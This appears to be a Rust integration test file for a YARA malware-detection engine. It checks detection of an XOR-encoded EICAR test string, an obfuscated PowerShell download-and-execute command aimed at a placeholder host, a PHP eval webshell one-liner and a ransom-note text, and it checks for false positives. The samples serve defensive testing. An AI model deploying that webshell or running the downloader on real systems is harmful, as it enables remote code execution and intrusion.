// SPDX-License-Identifier: MPL-2.0

//! Integration tests for `s8guard_core::yara_engine`.
//!
//! Red Line 5 compliance: the standard 68-byte EICAR test string is NEVER stored
//! in plaintext anywhere in source code; it is stored XORed with `0x55` and
//! reconstructed solely inside RAM during test execution.

use std::sync::Arc;
use std::time::Duration;

use s8guard_core::{hash_bytes, YaraEngine, YaraRuleSource};
use s8guard_types::{DetectionSource, S8Error, ScanVerdict, ThreatSeverity};

/// Standard 68-byte EICAR antivirus test vector XOR-obfuscated with `0x55`.
/// Reconstructed strictly in memory at runtime (Red Line 5).
const EICAR_XOR_55: [u8; 68] = [
    0x0D, 0x60, 0x1A, 0x74, 0x05, 0x70, 0x15, 0x14, 0x05, 0x0E, 0x61, 0x09, 0x05, 0x0F, 0x0D, 0x60,
    0x61, 0x7D, 0x05, 0x0B, 0x7C, 0x62, 0x16, 0x16, 0x7C, 0x62, 0x28, 0x71, 0x10, 0x1C, 0x16, 0x14,
    0x07, 0x78, 0x06, 0x01, 0x14, 0x1B, 0x11, 0x14, 0x07, 0x11, 0x78, 0x14, 0x1B, 0x01, 0x1C, 0x03,
    0x1C, 0x07, 0x00, 0x06, 0x78, 0x01, 0x10, 0x06, 0x01, 0x78, 0x13, 0x1C, 0x19, 0x10, 0x74, 0x71,
    0x1D, 0x7E, 0x1D, 0x7F,
];

/// Official SHA-256 digest of the 68-byte EICAR standard antivirus test file.
const OFFICIAL_EICAR_SHA256: &str =
    "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f";

fn assemble_eicar_in_ram() -> Vec<u8> {
    EICAR_XOR_55.iter().map(|&b| b ^ 0x55).collect()
}

#[test]
fn builtin_rules_detect_dynamic_eicar_in_ram() {
    let eicar = assemble_eicar_in_ram();
    assert_eq!(eicar.len(), 68);
    assert_eq!(
        hash_bytes(&eicar).to_hex(),
        OFFICIAL_EICAR_SHA256,
        "XOR-decoded buffer must cryptographically match official 68-byte EICAR SHA-256"
    );

    let engine = YaraEngine::with_builtin_rules().expect("compile built-in YARA-X rules");
    assert!(engine.rule_count() >= 5);

    let report = engine.scan_bytes(&eicar).expect("scan EICAR buffer");
    let primary = report
        .primary_match()
        .expect("EICAR buffer must trigger built-in EICAR rule");
    assert_eq!(primary.rule_name, "S8_EICAR_Standard_Test_File");
    assert_eq!(primary.threat_name, "EICAR-Test-File");
    assert_eq!(primary.severity, ThreatSeverity::Critical);
    assert_eq!(
        report.to_verdict(),
        ScanVerdict::Malicious {
            threat_name: "EICAR-Test-File".to_string(),
            severity: ThreatSeverity::Critical,
            source: DetectionSource::YaraRule {
                rule_name: "S8_EICAR_Standard_Test_File".to_string(),
            },
        }
    );

    // Trailing CRLF up to 128 bytes is also valid per EICAR standard.
    let mut eicar_with_crlf = eicar;
    eicar_with_crlf.extend_from_slice(b"\r\n");
    let report_crlf = engine
        .scan_bytes(&eicar_with_crlf)
        .expect("scan EICAR with CRLF");
    assert!(!report_crlf.is_clean());
}

#[test]
fn builtin_rules_detect_script_webshell_ransom_note_with_zero_fp() {
    let engine = YaraEngine::with_builtin_rules().expect("compile built-in rules");

    // 1. Obfuscated PowerShell downloader.
    let ps_downloader = concat!(
        "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass ",
        "-EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcA ",
        "# Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/stage.ps1')"
    );
    let r_ps = engine
        .scan_bytes(ps_downloader.as_bytes())
        .expect("scan powershell downloader");
    let m_ps = r_ps.primary_match().expect("must match PowerShell rule");
    assert_eq!(m_ps.rule_name, "S8_PowerShell_Obfuscated_Downloader");
    assert_eq!(m_ps.severity, ThreatSeverity::High);

    // 2. PHP webshell.
    let php_shell = b"<?php @eval(base64_decode($_POST['cmd'])); ?>";
    let r_php = engine.scan_bytes(php_shell).expect("scan php webshell");
    let m_php = r_php.primary_match().expect("must match PHP webshell rule");
    assert_eq!(m_php.rule_name, "S8_Webshell_PHP_Obfuscated_Exec");
    assert_eq!(m_php.severity, ThreatSeverity::Critical);

    // 3. Ransomware note.
    let ransom_note = concat!(
        "ATTENTION! All your files have been encrypted with military-grade cryptography.\n",
        "To obtain your unique decryption key, install Tor Browser and pay 0.5 Bitcoin.\n",
        "Do not rename encrypted files."
    );
    let r_note = engine
        .scan_bytes(ransom_note.as_bytes())
        .expect("scan ransom note");
    let m_note = r_note.primary_match().expect("must match ransom note rule");
    assert_eq!(m_note.rule_name, "S8_Ransomware_Note_Generic");
    assert_eq!(m_note.severity, ThreatSeverity::Medium);

    // 4. Clean documents and normal admin scripts must NOT trigger false positives.
    let clean_samples: &[&[u8]] = &[
        b"Hello, Studio0808 Guard! This is a normal UTF-8 document discussing security.",
        b"<?php echo htmlspecialchars($_GET['name'] ?? 'guest', ENT_QUOTES); ?>",
        b"Write-Host 'Starting daily backup'; Get-ChildItem C:\\Data | Measure-Object",
        b"Bitcoin price newsletter: market summary for Q4 without any threat indicators.",
    ];
    for sample in clean_samples {
        let report = engine.scan_bytes(sample).expect("scan clean sample");
        assert!(
            report.is_clean(),
            "clean sample triggered unexpected YARA match: {:?}",
            report.matches
        );
    }
}

#[test]
fn metadata_severity_and_threat_name_ordering() {
    let rules_src = r#"
rule Synthetic_Medium_Rule {
    meta:
        threat_name = "Test.Synthetic.Medium"
        severity = "medium"
    strings:
        $a = "STUDIO0808_MULTI_HIT_MARKER"
    condition:
        $a
}

rule Synthetic_Critical_Rule {
    meta:
        threat_name = "Test.Synthetic.Critical"
        severity = "critical"
    strings:
        $a = "STUDIO0808_MULTI_HIT_MARKER"
    condition:
        $a
}

rule Synthetic_Default_Meta_Rule {
    strings:
        $a = "STUDIO0808_MULTI_HIT_MARKER"
    condition:
        $a
}
"#;

    let engine = YaraEngine::from_source("test/multi.yar", rules_src).expect("compile multi rules");
    let report = engine
        .scan_bytes(b"prefix STUDIO0808_MULTI_HIT_MARKER suffix")
        .expect("scan multi hit");

    assert_eq!(report.matches.len(), 3);
    assert_eq!(report.matches[0].rule_name, "Synthetic_Critical_Rule");
    assert_eq!(report.matches[0].severity, ThreatSeverity::Critical);
    assert_eq!(report.matches[0].threat_name, "Test.Synthetic.Critical");

    // Missing metadata falls back to High severity and `YARA.<rule_name>`.
    assert_eq!(report.matches[1].rule_name, "Synthetic_Default_Meta_Rule");
    assert_eq!(report.matches[1].severity, ThreatSeverity::High);
    assert_eq!(
        report.matches[1].threat_name,
        "YARA.Synthetic_Default_Meta_Rule"
    );

    assert_eq!(report.matches[2].rule_name, "Synthetic_Medium_Rule");
    assert_eq!(report.matches[2].severity, ThreatSeverity::Medium);
}

#[test]
fn isolated_compilation_skips_broken_source_and_reports_line_number() {
    let valid_rule = YaraRuleSource::new(
        "rules/good.yar",
        r#"
rule Good_Marker_Rule {
    meta:
        threat_name = "Test.Good.Marker"
        severity = "high"
    strings:
        $m = "S8GUARD_GOOD_RULE_TOKEN"
    condition:
        $m
}
"#,
    );

    let broken_rule = YaraRuleSource::new(
        "rules/broken.yar",
        "rule Broken_Syntax {\n    strings:\n        $a = \"ok\"\n    condition:\n        $undefined_var\n}\n",
    );

    let compile_report = YaraEngine::from_sources_isolated(&[broken_rule, valid_rule])
        .expect("isolated compilation must succeed even when one file is broken");

    assert_eq!(compile_report.loaded_sources, 1);
    assert_eq!(compile_report.errors.len(), 1);
    assert_eq!(compile_report.errors[0].origin, "rules/broken.yar");
    assert_eq!(compile_report.errors[0].line, Some(5));

    // Valid rules still match normally.
    let scan_report = compile_report
        .engine
        .scan_bytes(b"payload S8GUARD_GOOD_RULE_TOKEN end")
        .expect("scan with isolated engine");
    let hit = scan_report
        .primary_match()
        .expect("valid rule must still match");
    assert_eq!(hit.threat_name, "Test.Good.Marker");
}

#[test]
fn strict_compilation_rejects_includes_and_zero_timeout() {
    let include_attempt = r#"
include "nonexistent.yar"
rule Should_Not_Compile { condition: true }
"#;
    let err = YaraEngine::from_source("untrusted.yar", include_attempt)
        .expect_err("include directive must be blocked");
    assert!(matches!(err, S8Error::Engine(_)));

    let engine = YaraEngine::with_builtin_rules().expect("compile builtin");
    let timeout_err = engine
        .with_timeout(Duration::ZERO)
        .expect_err("zero timeout must be rejected");
    assert!(matches!(timeout_err, S8Error::InvalidConfig(_)));
}

#[test]
fn concurrent_multi_thread_scanning_shares_compiled_rules() {
    let engine = Arc::new(YaraEngine::with_builtin_rules().expect("compile builtin"));
    let eicar = Arc::new(assemble_eicar_in_ram());

    std::thread::scope(|scope| {
        for idx in 0..8 {
            let eng = Arc::clone(&engine);
            let sample = Arc::clone(&eicar);
            scope.spawn(move || {
                for round in 0..20 {
                    if (idx + round) % 2 == 0 {
                        let r = eng.scan_bytes(&sample).expect("scan eicar concurrently");
                        assert_eq!(
                            r.primary_match().map(|m| m.rule_name.as_str()),
                            Some("S8_EICAR_Standard_Test_File")
                        );
                    } else {
                        let r = eng
                            .scan_bytes(b"completely benign concurrent payload")
                            .expect("scan clean concurrently");
                        assert!(r.is_clean());
                    }
                }
            });
        }
    });
}
